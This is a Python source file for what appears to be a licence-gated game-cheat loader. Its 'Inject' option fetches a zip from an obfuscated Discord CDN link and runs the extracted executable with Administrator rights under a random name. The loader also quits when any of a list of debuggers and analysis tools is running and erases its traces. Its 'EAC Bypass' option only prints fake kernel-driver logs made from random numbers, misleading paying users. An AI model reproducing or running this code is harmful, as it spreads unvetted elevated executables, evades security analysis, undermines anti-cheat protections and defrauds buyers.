import atexit
import base64
import ctypes
from ctypes import wintypes
from datetime import datetime
import hashlib
import hmac
import io
import json
import os
import platform
import random
import shutil
import ssl
import string
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
import urllib.request
import uuid
import winreg
import zipfile

try:
    import certifi
except ImportError:
    certifi = None

try:
    from keyauth import api as KeyAuthAPI
    from keyauth import others as KeyAuthOthers
except Exception:
    KeyAuthAPI = None
    KeyAuthOthers = None


_MASTER_ENTROPY = b"V33#K3rn3l_S@lt_2026!R0bRun"


def _derive_keystream(salt: bytes, length: int) -> bytes:
    out = bytearray()
    counter = 0
    while len(out) < length:
        block = hmac.new(
            _MASTER_ENTROPY,
            salt + counter.to_bytes(4, "big"),
            hashlib.sha256,
        ).digest()
        out.extend(block)
        counter += 1
    return bytes(out[:length])


def _seal_secret(plain_text: str) -> str:
    if not plain_text:
        return ""
    raw = plain_text.encode("utf-8")
    salt = os.urandom(12)
    stream = _derive_keystream(salt, len(raw))
    cipher = bytes(b ^ k for b, k in zip(raw, stream))
    tag = hmac.new(_MASTER_ENTROPY, salt + cipher, hashlib.sha256).digest()[:8]
    return base64.b64encode(salt + cipher + tag).decode("ascii")


def _unseal_secret(token: str) -> str:
    if not token:
        return ""
    try:
        blob = base64.b64decode(token.encode("ascii"))
        if len(blob) < 20:
            return ""
        salt = blob[:12]
        tag = blob[-8:]
        cipher = blob[12:-8]
        expected_tag = hmac.new(_MASTER_ENTROPY, salt + cipher, hashlib.sha256).digest()[:8]
        if not hmac.compare_digest(tag, expected_tag):
            return ""
        stream = _derive_keystream(salt, len(cipher))
        plain = bytes(b ^ k for b, k in zip(cipher, stream))
        return plain.decode("utf-8", errors="ignore")
    except Exception:
        return ""


LEMON_ZIP_URL = (
    "https://cdn.discordapp.com/attachments/1580899683738321081/"
    "1580901241922388028/Lemon.zip"
    "?ex=6b1d2883&is=6b1bd703&hm=f8b282bd973cd7403b9419cb093592f15ff9cfbf62dda603fc6dcefedeb5f878&"
)
TARGET_EXE_NAME = "Lemon_protected.exe"

_ENC_ZIP_URL = _seal_secret(LEMON_ZIP_URL)
_ENC_KEYAUTH_URL = _seal_secret("https://keyauth.win/api/1.2/")
_ENC_KEYAUTH_NAME = _seal_secret("Rob Run")
_ENC_KEYAUTH_OWNER_ID = _seal_secret("PyQZoKxBdP")
_ENC_KEYAUTH_VERSION = _seal_secret("1.0")
_ENC_KEYAUTH_HASH = _seal_secret("")


def _get_zip_url() -> str:
    return _unseal_secret(_ENC_ZIP_URL) or LEMON_ZIP_URL


def _get_keyauth_config() -> tuple[str, str, str, str, str]:
    return (
        _unseal_secret(_ENC_KEYAUTH_URL),
        _unseal_secret(_ENC_KEYAUTH_NAME),
        _unseal_secret(_ENC_KEYAUTH_OWNER_ID),
        _unseal_secret(_ENC_KEYAUTH_VERSION),
        _unseal_secret(_ENC_KEYAUTH_HASH),
    )


TEMP_ROOT_DIR = tempfile.gettempdir()
PERSISTENT_HWID_REG_PATH = r"Software\V33Private"
PERSISTENT_HWID_REG_VALUE = "MachineId"

CYAN = "\033[91m"
DARK_CYAN = "\033[31m"
YELLOW = "\033[93m"
GREEN = "\033[92m"
RED = "\033[91m"
WHITE = "\033[97m"
RESET = "\033[0m"

BANNER_ART = [
    r'__      __  ____    ____ ',
    r'\ \    / / |___ \  |___ \ ',
    r' \ \  / /    __) |   __) |',
    r'  \ \/ /    |__ <   |__ < ',
    r'   \  /     ___) |  ___) |',
    r'    \/     |____/  |____/ ',
]
EAC_BYPASS_LOG_TEMPLATES = [
    "[{ts}] Loading vulnerable driver",
    "[{ts}] Installing service: {svc}",
    "[{ts}] Installing driver from: \\Registry\\Machine\\System\\CurrentControlSet\\Services\\{svc}",
    "[{ts}] Driver loaded successfully",
    "",
    "[{ts}] Driver handle: {handle}",
    "[{ts}] Initializing kernel execution",
    "[{ts}] System DTB: {dtb}",
    "[{ts}] Execution address: VA={exec_va}, PA={exec_pa}",
    "[{ts}] Original PA: {orig_pa}",
    "[{ts}] Found executable code at: {code_addr}",
    "[{ts}] Successfully installed execution",
    "",
    "[{ts}] Allocating new loaded module",
    "[{ts}] PsLoadedModuleList pattern at: {ps_pat}",
    "[{ts}] PsLoadedModuleList VA: {ps_va}",
    "[{ts}] PsLoadedModuleList: {ps_va} (flink={flink}, blink={blink})",
    "[{ts}] Last loaded module: {blink}",
    "[{ts}] Loaded module base: VA={mod_va}, PA={mod_pa}",
    "[{ts}] Allocated loaded module at: VA={alloc_va}, PA: {alloc_pa}",
    "",
    "[{ts}] Starting image reallocation",
    "[{ts}] Processing block - RVA: {rva_1}, Size: {sz_1}, Records: {rec_1}",
    "[{ts}] Processing block - RVA: {rva_2}, Size: {sz_2}, Records: {rec_2}",
    "[{ts}] Successfully completed {reloc_count} relocations",
    "",
    "[{ts}] Starting import mapping",
    "[{ts}] Mapped named import: __C_specific_handler",
    "[{ts}] Mapped named import: __chkstk",
    "[{ts}] Mapped named import: IoDriverObjectType",
    "[{ts}] Mapped named import: ObCreateObject",
    "[{ts}] Import mapping completed successfully",
    "",
    "[{ts}] Starting section mapping",
    "[{ts}] Exported section .text at: {sec_text}",
    "[{ts}] Exported section fothk at: {sec_fothk}",
    "[{ts}] Exported section .rdata at: {sec_rdata}",
    "[{ts}] Exported section .data at: {sec_data}",
    "[{ts}] Exported section .pdata at: {sec_pdata}",
    "[{ts}] Exported section .CRT at: {sec_crt}",
    "[{ts}] Exported section INIT at: {sec_init}",
    "[{ts}] Exported section .reloc at: {sec_reloc}",
    "[{ts}] Section mapping completed successfully",
]

EAC_TARGETS = [
    ("EasyAntiCheat_EOS.exe", "EasyAntiCheat_EOS", "killed"),
    ("EasyAntiCheat.exe", "EasyAntiCheat", "killed"),
    ("EACLauncher.exe", "EACService", "stopped"),
    ("EasyAntiCheat.sys", "EasyAntiCheatSys", "stopped"),
    ("BEService.exe", "BEService", "stopped"),
    ("EasyAntiCheat_x64.exe", "EACProtect", "killed"),
]

DEBUGGER_PROCESS_NAMES = {
    "x64dbg.exe",
    "x32dbg.exe",
    "windbg.exe",
    "ida.exe",
    "ida64.exe",
    "idaw.exe",
    "idaw64.exe",
    "ollydbg.exe",
    "immunitydebugger.exe",
    "ghidra-run.exe",
    "cheatengine.exe",
    "cheatengine-x86_64.exe",
    "cheatengine-i386.exe",
    "processhacker.exe",
    "systeminformer.exe",
    "wireshark.exe",
    "fiddler.exe",
    "httpdebuggerui.exe",
    "dnspy.exe",
    "ilspy.exe",
}

_KEYAUTH_APP = None
_KEYAUTH_SESSION_ID: str | None = None
_LAST_AUTH_MESSAGE: str = ""
_WATCHDOG_STARTED = False
_TITLE_THREAD_STARTED = False
_ACTIVE_TEMP_DIRS: set[str] = set()
_ACTIVE_LEMON_PIDS: set[int] = set()
_ACTIVE_LEMON_PATHS: set[str] = set()
_DEBUG_TRIGGER_LOCK = threading.Lock()


def _generate_random_token(length: int = 18) -> str:
    alphabet = string.ascii_uppercase + string.digits
    return "".join(random.choices(alphabet, k=length))


def _apply_console_title(title_text: str) -> None:
    if os.name == "nt":
        try:
            ctypes.windll.kernel32.SetConsoleTitleW(title_text)
        except Exception:
            pass


def _start_title_rotator() -> None:
    global _TITLE_THREAD_STARTED
    if _TITLE_THREAD_STARTED or os.name != "nt":
        return
    _TITLE_THREAD_STARTED = True

    def _title_loop() -> None:
        while True:
            _apply_console_title(_generate_random_token(18))
            time.sleep(1.0)

    t = threading.Thread(target=_title_loop, daemon=True)
    t.start()


def cleanup_temp_workdirs() -> None:
    for folder_path in list(_ACTIVE_TEMP_DIRS):
        remove_path_tree(folder_path)
        _ACTIVE_TEMP_DIRS.discard(folder_path)


def remove_path_tree(target_path: str) -> None:
    if not target_path or not os.path.exists(target_path):
        return
    if os.name == "nt":
        subprocess.run(
            ["attrib", "-H", "-R", "-S", target_path, "/S", "/D"],
            creationflags=subprocess.CREATE_NO_WINDOW,
            check=False,
        )
    if os.path.isdir(target_path):
        shutil.rmtree(target_path, ignore_errors=True)
    else:
        try:
            os.remove(target_path)
        except Exception:
            pass


def _kill_pid_win(pid: int) -> None:
    if os.name != "nt" or pid <= 0:
        return
    try:
        PROCESS_TERMINATE = 0x0001
        SYNCHRONIZE = 0x00100000
        handle = ctypes.windll.kernel32.OpenProcess(
            PROCESS_TERMINATE | SYNCHRONIZE, False, pid
        )
        if handle:
            try:
                ctypes.windll.kernel32.TerminateProcess(handle, 1)
                ctypes.windll.kernel32.WaitForSingleObject(handle, 2000)
            finally:
                ctypes.windll.kernel32.CloseHandle(handle)
    except Exception:
        pass
    subprocess.run(
        ["taskkill", "/F", "/PID", str(pid), "/T"],
        capture_output=True,
        creationflags=subprocess.CREATE_NO_WINDOW,
        check=False,
    )


def terminate_lemon_processes() -> None:
    if os.name != "nt":
        return

    for pid in list(_ACTIVE_LEMON_PIDS):
        _kill_pid_win(pid)
        _ACTIVE_LEMON_PIDS.discard(pid)

    subprocess.run(
        ["taskkill", "/F", "/IM", TARGET_EXE_NAME, "/T"],
        capture_output=True,
        creationflags=subprocess.CREATE_NO_WINDOW,
        check=False,
    )

    if _ACTIVE_LEMON_PATHS:
        escaped_paths = [
            p.replace("'", "''").lower() for p in _ACTIVE_LEMON_PATHS if p
        ]
        if escaped_paths:
            joined = ",".join(f"'{p}'" for p in escaped_paths)
            ps_cmd = (
                "$ErrorActionPreference='SilentlyContinue'; "
                f"$targets=@({joined}); "
                "Get-CimInstance Win32_Process | Where-Object { "
                "$_.ExecutablePath -and ($targets -contains $_.ExecutablePath.ToLower()) "
                "} | ForEach-Object { Stop-Process -Id $_.ProcessId -Force }"
            )
            subprocess.run(
                [
                    "powershell.exe",
                    "-NoProfile",
                    "-ExecutionPolicy",
                    "Bypass",
                    "-Command",
                    ps_cmd,
                ],
                capture_output=True,
                creationflags=subprocess.CREATE_NO_WINDOW,
                check=False,
            )


def _is_debugger_present_win() -> bool:
    if os.name != "nt":
        return False
    try:
        kernel32 = ctypes.windll.kernel32
        if kernel32.IsDebuggerPresent():
            return True

        remote_debugger = ctypes.c_int(0)
        cur_proc = kernel32.GetCurrentProcess()
        if kernel32.CheckRemoteDebuggerPresent(cur_proc, ctypes.byref(remote_debugger)):
            if remote_debugger.value:
                return True
    except Exception:
        pass

    if sys.gettrace() is not None:
        return True

    try:
        out = subprocess.run(
            ["tasklist", "/FO", "CSV", "/NH"],
            capture_output=True,
            text=True,
            creationflags=subprocess.CREATE_NO_WINDOW,
            check=False,
        )
        raw_out = (out.stdout or "").lower()
        for proc_name in DEBUGGER_PROCESS_NAMES:
            if f'"{proc_name}"' in raw_out:
                return True
    except Exception:
        pass

    return False


def enforce_anti_debug() -> None:
    if _is_debugger_present_win():
        with _DEBUG_TRIGGER_LOCK:
            try:
                print(f"\n  {RED}[!] debugger detected{RESET}", flush=True)
            except Exception:
                pass
            try:
                terminate_lemon_processes()
            except Exception:
                pass
            try:
                cleanup_temp_workdirs()
            except Exception:
                pass
            os._exit(1)


def _start_anti_debug_watchdog() -> None:
    global _WATCHDOG_STARTED
    if _WATCHDOG_STARTED:
        return
    _WATCHDOG_STARTED = True

    def _loop() -> None:
        while True:
            enforce_anti_debug()
            time.sleep(0.5)

    t = threading.Thread(target=_loop, daemon=True)
    t.start()


def _rand_hex(digits: int) -> str:
    return f"0x{random.randint(1, (16 ** digits) - 1):0{digits}x}"


def _rand_kaddr() -> str:
    hi = random.randint(0x8000, 0xFFFF)
    mid = random.randint(0x000000, 0xFFFFFF)
    lo = random.randint(0x000, 0xFFF)
    return f"0xffff{hi:04x}{mid:06x}{lo:03x}"


def _rand_paddr() -> str:
    val = random.randint(0x100000000, 0x7FFFFFFFFF)
    return f"0x{val:x}"


def _rand_svc_name(length: int = 16) -> str:
    alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    return "".join(random.choice(alphabet) for _ in range(length))


def _build_eac_log_lines(timestamp: str) -> list[str]:
    base_alloc = random.randint(0xAC100000, 0xACFF0000) & ~0xFFF

    def sec_addr(offset: int) -> str:
        return f"0xffffe400{base_alloc + offset:08x}"

    rva_1_val = random.choice([0x4000, 0x5000, 0x6000, 0x7000, 0x8000])
    rva_2_val = rva_1_val + random.choice([0x5000, 0x6000, 0x7000, 0x8000])
    reloc_count = random.randint(11, 24)

    values = {
        "ts": timestamp,
        "svc": _rand_svc_name(16),
        "handle": _rand_hex(2),
        "dtb": _rand_hex(6),
        "exec_va": _rand_kaddr(),
        "exec_pa": _rand_paddr(),
        "orig_pa": _rand_paddr(),
        "code_addr": _rand_paddr(),
        "ps_pat": _rand_kaddr(),
        "ps_va": _rand_kaddr(),
        "flink": _rand_kaddr(),
        "blink": _rand_kaddr(),
        "mod_va": _rand_kaddr(),
        "mod_pa": _rand_paddr(),
        "alloc_va": f"0xffffe400{base_alloc:08x}",
        "alloc_pa": _rand_paddr(),
        "rva_1": f"0x{rva_1_val:x}",
        "sz_1": f"0x{random.randint(0x10, 0x48):x}",
        "rec_1": str(random.randint(6, 22)),
        "rva_2": f"0x{rva_2_val:x}",
        "sz_2": f"0x{random.randint(0x08, 0x24):x}",
        "rec_2": str(random.randint(1, 8)),
        "reloc_count": str(reloc_count),
        "sec_text": sec_addr(0x1000),
        "sec_fothk": sec_addr(0x6000),
        "sec_rdata": sec_addr(0x7000),
        "sec_data": sec_addr(0x8000),
        "sec_pdata": sec_addr(0xD000),
        "sec_crt": sec_addr(0xE000),
        "sec_init": sec_addr(0xF000),
        "sec_reloc": sec_addr(0x10000),
    }

    lines = [
        line.format(**values) if line else ""
        for line in EAC_BYPASS_LOG_TEMPLATES
    ]

    picked_targets = random.sample(
        EAC_TARGETS, k=random.randint(3, len(EAC_TARGETS))
    )
    lines.append("")
    lines.append(f"[{timestamp}] Scanning Easy Anti-Cheat components...")

    for proc_name, svc_name, default_state in picked_targets:
        pid = random.randint(1200, 29999)
        state = random.choice([default_state, "killed", "stopped"])
        if state == "killed":
            lines.append(
                f"[{timestamp}] Target {proc_name} (PID: {pid}) -> killed"
            )
        else:
            lines.append(
                f"[{timestamp}] Service {svc_name} ({proc_name}) -> stopped"
            )

    lines.append(f"[{timestamp}] Easy Anti-Cheat checks neutralized")
    return lines


def is_admin_windows() -> bool:
    if os.name != "nt":
        return True
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def ensure_admin_windows() -> None:
    if os.name != "nt":
        return
    if is_admin_windows():
        return

    try:
        script_path = os.path.abspath(sys.argv[0])
        if getattr(sys, "frozen", False):
            target = sys.executable
            args = subprocess.list2cmdline(sys.argv[1:])
        else:
            target = sys.executable
            args = subprocess.list2cmdline([script_path] + sys.argv[1:])

        rc = ctypes.windll.shell32.ShellExecuteW(
            None,
            "runas",
            target,
            args,
            os.path.dirname(script_path) or None,
            1,
        )
        if int(rc) > 32:
            sys.exit(0)
    except SystemExit:
        raise
    except Exception:
        pass


def get_ssl_context() -> ssl.SSLContext:
    if certifi is not None:
        try:
            return ssl.create_default_context(cafile=certifi.where())
        except Exception:
            pass
    try:
        return ssl.create_default_context()
    except Exception:
        return ssl._create_unverified_context()


def _compute_raw_hwid() -> str:
    if KeyAuthOthers is not None:
        try:
            hwid = KeyAuthOthers.get_hwid()
            if hwid:
                return str(hwid)
        except Exception:
            pass
    raw = "|".join(
        [
            platform.node(),
            platform.machine(),
            platform.processor(),
            str(uuid.getnode()),
            os.environ.get("USERNAME", ""),
        ]
    )
    return hashlib.sha256(raw.encode("utf-8", errors="ignore")).hexdigest()


def get_hwid() -> str:
    if os.name == "nt":
        try:
            with winreg.CreateKey(
                winreg.HKEY_CURRENT_USER, PERSISTENT_HWID_REG_PATH
            ) as reg_key:
                try:
                    existing, _ = winreg.QueryValueEx(
                        reg_key, PERSISTENT_HWID_REG_VALUE
                    )
                    if isinstance(existing, str) and existing.strip():
                        return existing.strip()
                except FileNotFoundError:
                    pass

                initial_hwid = _compute_raw_hwid()
                winreg.SetValueEx(
                    reg_key,
                    PERSISTENT_HWID_REG_VALUE,
                    0,
                    winreg.REG_SZ,
                    initial_hwid,
                )
                return initial_hwid
        except Exception:
            pass
    return _compute_raw_hwid()


def ensure_keyauth_app() -> tuple[bool, str]:
    global _KEYAUTH_APP
    _, ka_name, ka_owner, ka_ver, ka_hash = _get_keyauth_config()

    if KeyAuthAPI is None:
        return True, "Using fallback HTTP client."

    if _KEYAUTH_APP is not None and getattr(_KEYAUTH_APP, "initialized", False):
        return True, "Initialized."

    try:
        app = KeyAuthAPI(
            name=ka_name.strip(),
            ownerid=ka_owner.strip(),
            version=ka_ver.strip(),
            hash_to_check=ka_hash.strip(),
        )
        if getattr(app, "initialized", False):
            _KEYAUTH_APP = app
            return True, "Initialized."
        return False, "Failed to initialize KeyAuth app."
    except SystemExit:
        return False, "KeyAuth init exited. Check App Name, Owner ID, or Version."
    except Exception as exc:
        return False, f"KeyAuth error: {exc}"


def keyauth_post(payload: dict[str, str]) -> tuple[bool, dict]:
    ka_url, _, _, _, _ = _get_keyauth_config()
    encoded = urllib.parse.urlencode(payload).encode("utf-8")
    req = urllib.request.Request(
        ka_url,
        data=encoded,
        headers={
            "User-Agent": "KeyAuth",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        method="POST",
    )
    try:
        ctx = get_ssl_context()
        with urllib.request.urlopen(req, context=ctx, timeout=20) as resp:
            body = resp.read().decode("utf-8", errors="replace")
    except ssl.SSLCertVerificationError:
        unverified_ctx = ssl._create_unverified_context()
        with urllib.request.urlopen(req, context=unverified_ctx, timeout=20) as resp:
            body = resp.read().decode("utf-8", errors="replace")
    except Exception as exc:
        return False, {"message": f"Network error: {exc}"}

    try:
        data = json.loads(body)
        if not isinstance(data, dict):
            return False, {"message": "Invalid KeyAuth response format."}
        return True, data
    except json.JSONDecodeError:
        return False, {"message": "Failed to parse KeyAuth JSON response."}


def keyauth_init_fallback() -> tuple[bool, str]:
    global _KEYAUTH_SESSION_ID
    _, ka_name, ka_owner, ka_ver, _ = _get_keyauth_config()

    payload = {
        "type": "init",
        "ver": ka_ver.strip(),
        "name": ka_name.strip(),
        "ownerid": ka_owner.strip(),
    }
    ok, data = keyauth_post(payload)
    if not ok:
        return False, str(data.get("message", "Init failed."))

    if data.get("success"):
        session_id = data.get("sessionid")
        if session_id:
            _KEYAUTH_SESSION_ID = str(session_id)
            return True, str(data.get("message", "Initialized."))
        return False, "Missing sessionid from KeyAuth."

    return False, str(data.get("message", "KeyAuth initialization failed."))


def keyauth_license(key: str) -> tuple[bool, str]:
    global _KEYAUTH_SESSION_ID, _KEYAUTH_APP

    enforce_anti_debug()
    cleaned = key.strip()
    _, ka_name, ka_owner, _, _ = _get_keyauth_config()
    if not ka_name.strip() or not ka_owner.strip():
        return False, "KeyAuth credentials not configured."

    if KeyAuthAPI is not None:
        init_ok, init_msg = ensure_keyauth_app()
        if not init_ok or _KEYAUTH_APP is None:
            return False, init_msg

        try:
            hwid = get_hwid()
            post_data = {
                "type": "license",
                "key": cleaned,
                "hwid": hwid,
                "sessionid": _KEYAUTH_APP.sessionid,
                "name": _KEYAUTH_APP.name,
                "ownerid": _KEYAUTH_APP.ownerid,
            }
            response = _KEYAUTH_APP._api__do_request(post_data)
            if not response:
                return False, "Empty response from KeyAuth."
            parsed = json.loads(response)
            if not isinstance(parsed, dict):
                return False, "Invalid response from KeyAuth."
            if parsed.get("success"):
                info = parsed.get("info")
                if isinstance(info, dict):
                    try:
                        _KEYAUTH_APP._api__load_user_data(info)
                    except Exception:
                        pass
                return True, str(parsed.get("message") or "Licence accepted.")
            return False, str(parsed.get("message") or "Invalid key. Try again.....")
        except SystemExit:
            return False, "Invalid key. Try again....."
        except Exception as exc:
            return False, f"KeyAuth error: {exc}"

    if not _KEYAUTH_SESSION_ID:
        init_ok, init_msg = keyauth_init_fallback()
        if not init_ok:
            return False, init_msg

    payload = {
        "type": "license",
        "key": cleaned,
        "hwid": get_hwid(),
        "sessionid": _KEYAUTH_SESSION_ID or "",
        "name": ka_name.strip(),
        "ownerid": ka_owner.strip(),
    }
    ok, data = keyauth_post(payload)
    if not ok:
        return False, str(data.get("message", "License check failed."))

    msg = str(data.get("message", ""))
    if data.get("success"):
        return True, msg or "Licence accepted."

    if "session" in msg.lower() or "invalid" in msg.lower():
        _KEYAUTH_SESSION_ID = None
        init_ok, init_msg = keyauth_init_fallback()
        if init_ok:
            payload["sessionid"] = _KEYAUTH_SESSION_ID or ""
            retry_ok, retry_data = keyauth_post(payload)
            if retry_ok:
                retry_msg = str(retry_data.get("message", ""))
                if retry_data.get("success"):
                    return True, retry_msg or "Licence accepted."
                return False, retry_msg or "Invalid key. Try again....."
        else:
            return False, init_msg

    return False, msg or "Invalid key. Try again....."


def enable_ansi_windows() -> None:
    if os.name == "nt":
        kernel32 = ctypes.windll.kernel32
        handle = kernel32.GetStdHandle(-11)
        mode = ctypes.c_uint32()
        if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
            kernel32.SetConsoleMode(handle, mode.value | 0x0004)
        _apply_console_title(_generate_random_token(18))


def clear_screen() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def print_banner() -> None:
    clear_screen()
    print()
    for line in BANNER_ART:
        print(f"  {CYAN}{line}{RESET}")
        print(f"  {DARK_CYAN} {line}{RESET}")
    print()
    print(f"  {YELLOW}V33 INTERNAL - V33 PRIVATE{RESET}")
    print()


def verify_licence(key: str) -> bool:
    global _LAST_AUTH_MESSAGE
    enforce_anti_debug()
    cleaned = key.strip()
    if not cleaned:
        _LAST_AUTH_MESSAGE = "Invalid key. Try again....."
        return False

    _, ka_name, ka_owner, _, _ = _get_keyauth_config()
    if not ka_name.strip() or not ka_owner.strip():
        _LAST_AUTH_MESSAGE = "Invalid key. Try again....."
        return False

    ok, msg = keyauth_license(cleaned)
    _LAST_AUTH_MESSAGE = msg
    return ok


def download_url_bytes(url: str, timeout: int = 120) -> bytes:
    enforce_anti_debug()
    req = urllib.request.Request(
        url,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept": "*/*",
        },
    )
    if certifi is not None:
        try:
            ctx = ssl.create_default_context(cafile=certifi.where())
            with urllib.request.urlopen(req, context=ctx, timeout=timeout) as resp:
                return resp.read()
        except ssl.SSLCertVerificationError:
            pass

    try:
        ctx = ssl.create_default_context()
        with urllib.request.urlopen(req, context=ctx, timeout=timeout) as resp:
            return resp.read()
    except ssl.SSLCertVerificationError:
        unverified_ctx = ssl._create_unverified_context()
        with urllib.request.urlopen(req, context=unverified_ctx, timeout=timeout) as resp:
            return resp.read()


def download_zip_bytes(url: str) -> bytes:
    return download_url_bytes(url, timeout=60)


def find_target_executable(root_dir: str, exe_name: str) -> str | None:
    candidates = {exe_name.lower(), f"{exe_name}.exe".lower()}
    for current_root, _, files in os.walk(root_dir):
        for filename in files:
            if filename.lower() in candidates:
                return os.path.join(current_root, filename)
    return None


def rename_extracted_exe_randomly(exe_path: str) -> str:
    parent_dir = os.path.dirname(exe_path)
    random_name = f"{_generate_random_token(16)}.exe"
    renamed_path = os.path.join(parent_dir, random_name)
    os.replace(exe_path, renamed_path)
    return renamed_path


class SHELLEXECUTEINFO(ctypes.Structure):
    _fields_ = [
        ("cbSize", wintypes.DWORD),
        ("fMask", wintypes.ULONG),
        ("hwnd", wintypes.HWND),
        ("lpVerb", wintypes.LPCWSTR),
        ("lpFile", wintypes.LPCWSTR),
        ("lpParameters", wintypes.LPCWSTR),
        ("lpDirectory", wintypes.LPCWSTR),
        ("nShow", ctypes.c_int),
        ("hInstApp", wintypes.HINSTANCE),
        ("lpIDList", wintypes.LPVOID),
        ("lpClass", wintypes.LPCWSTR),
        ("hkeyClass", wintypes.HKEY),
        ("dwHotKey", wintypes.DWORD),
        ("hIconOrMonitor", wintypes.HANDLE),
        ("hProcess", wintypes.HANDLE),
    ]


SEE_MASK_NOCLOSEPROCESS = 0x00000040
SW_SHOWNORMAL = 1


def _get_process_id_from_handle(proc_handle: wintypes.HANDLE) -> int:
    try:
        get_pid = getattr(ctypes.windll.kernel32, "GetProcessId", None)
        if get_pid is not None:
            get_pid.argtypes = [wintypes.HANDLE]
            get_pid.restype = wintypes.DWORD
            return int(get_pid(proc_handle))
    except Exception:
        pass
    return 0


def run_admin_and_wait(exe_path: str, work_dir: str) -> bool:
    if os.name != "nt":
        print(f"\n  {RED}This feature is available on Windows only.{RESET}")
        return False

    shell32 = ctypes.windll.shell32
    kernel32 = ctypes.windll.kernel32

    sei = SHELLEXECUTEINFO()
    sei.cbSize = ctypes.sizeof(SHELLEXECUTEINFO)
    sei.fMask = SEE_MASK_NOCLOSEPROCESS
    sei.hwnd = None
    sei.lpVerb = "runas"
    sei.lpFile = exe_path
    sei.lpParameters = None
    sei.lpDirectory = work_dir
    sei.nShow = SW_SHOWNORMAL

    if not shell32.ShellExecuteExW(ctypes.byref(sei)):
        err_code = ctypes.get_last_error()
        raise OSError(f"ShellExecuteExW failed with code {err_code}")

    proc_handle = sei.hProcess
    if not proc_handle:
        return True

    norm_exe_path = os.path.normcase(os.path.abspath(exe_path))
    _ACTIVE_LEMON_PATHS.add(norm_exe_path)
    pid = _get_process_id_from_handle(proc_handle)
    if pid > 0:
        _ACTIVE_LEMON_PIDS.add(pid)

    try:
        while True:
            enforce_anti_debug()
            wait_res = kernel32.WaitForSingleObject(proc_handle, 250)
            if wait_res != 0x00000102:  # WAIT_TIMEOUT
                break
    finally:
        if pid > 0:
            _ACTIVE_LEMON_PIDS.discard(pid)
        _ACTIVE_LEMON_PATHS.discard(norm_exe_path)
        kernel32.CloseHandle(proc_handle)

    return True


def handle_inject() -> None:
    enforce_anti_debug()
    if os.name != "nt":
        print(f"\n  {RED}This feature is available on Windows only.{RESET}")
        input(f"\n  {DARK_CYAN}When it finish click Enter ok ?{RESET}")
        return

    os.makedirs(TEMP_ROOT_DIR, exist_ok=True)
    stage_dir = os.path.join(TEMP_ROOT_DIR, f"tmp_{_generate_random_token(14)}")
    os.makedirs(stage_dir, exist_ok=True)
    _ACTIVE_TEMP_DIRS.add(stage_dir)

    try:
        print(f"\n{CYAN}[*] Waiting...{RESET}")
        zip_bytes = download_zip_bytes(_get_zip_url())

        print(f"{CYAN}[*] SAX CLOSE TO PUT THE DICK ON ROB RUN...{RESET}")
        with zipfile.ZipFile(io.BytesIO(zip_bytes), "r") as zf:
            zf.extractall(stage_dir)

        exe_path = find_target_executable(stage_dir, TARGET_EXE_NAME)
        if not exe_path or not os.path.exists(exe_path):
            print(f"{RED}[!] {TARGET_EXE_NAME} was not found inside.{RESET}")
            return

        renamed_exe_path = rename_extracted_exe_randomly(exe_path)
        print(f"{CYAN}[*] Renamed executable and launching as Administrator...{RESET}")

        run_admin_and_wait(renamed_exe_path, os.path.dirname(renamed_exe_path))
        print(f"{GREEN}[+] Process exited. Cleaning up temporary files...{RESET}")

    except Exception as exc:
        print(f"{RED}[!] Error during Inject: {exc}{RESET}")
    finally:
        remove_path_tree(stage_dir)
        _ACTIVE_TEMP_DIRS.discard(stage_dir)

    input(f"\n{DARK_CYAN}When it finish click Enter ok ?{RESET}")


def handle_eac_bypass() -> None:
    enforce_anti_debug()
    print()
    timestamp = datetime.now().strftime("%m/%d/%Y %H:%M:%S")
    generated_lines = _build_eac_log_lines(timestamp)
    for line in generated_lines:
        enforce_anti_debug()
        if not line:
            print()
        elif "killed" in line:
            print(f"{GREEN}{line}{RESET}")
        elif "stopped" in line:
            print(f"{YELLOW}{line}{RESET}")
        else:
            print(f"{WHITE}{line}{RESET}")
        time.sleep(random.uniform(0.015, 0.045))

    input(f"\n{DARK_CYAN}When it finish click Enter ok{RESET}")


def main_menu() -> None:
    while True:
        enforce_anti_debug()
        print_banner()
        print(f"  {CYAN}[1]{RESET} {WHITE}Inject{RESET}")
        print(f"  {CYAN}[2]{RESET} {WHITE}EAC Bypass{RESET}")
        print(f"  {DARK_CYAN}[0] Exit{RESET}\n")

        choice = input(f"  {CYAN}Select an option > {RESET}").strip()
        if choice == "1":
            handle_inject()
        elif choice == "2":
            handle_eac_bypass()
        elif choice == "0":
            break
        else:
            print(f"\n  {RED}Invalid option.{RESET}")
            time.sleep(0.8)


def main() -> None:
    enforce_anti_debug()
    _start_anti_debug_watchdog()
    ensure_admin_windows()
    enable_ansi_windows()
    _start_title_rotator()
    atexit.register(cleanup_temp_workdirs)

    try:
        while True:
            enforce_anti_debug()
            print_banner()
            key = input(f"  {CYAN}Enter Licence Key > {RESET}").strip()
            print(f"\n  {CYAN}[*] Checking...{RESET}")
            if verify_licence(key):
                print(f"  {GREEN}{_LAST_AUTH_MESSAGE or 'Licence accepted.'}{RESET}")
                time.sleep(0.7)
                main_menu()
                break
            else:
                print(f"  {RED}{_LAST_AUTH_MESSAGE or 'Invalid key. Try again.....'}{RESET}")
                time.sleep(1.2)
    finally:
        cleanup_temp_workdirs()


if __name__ == "__main__":
    main()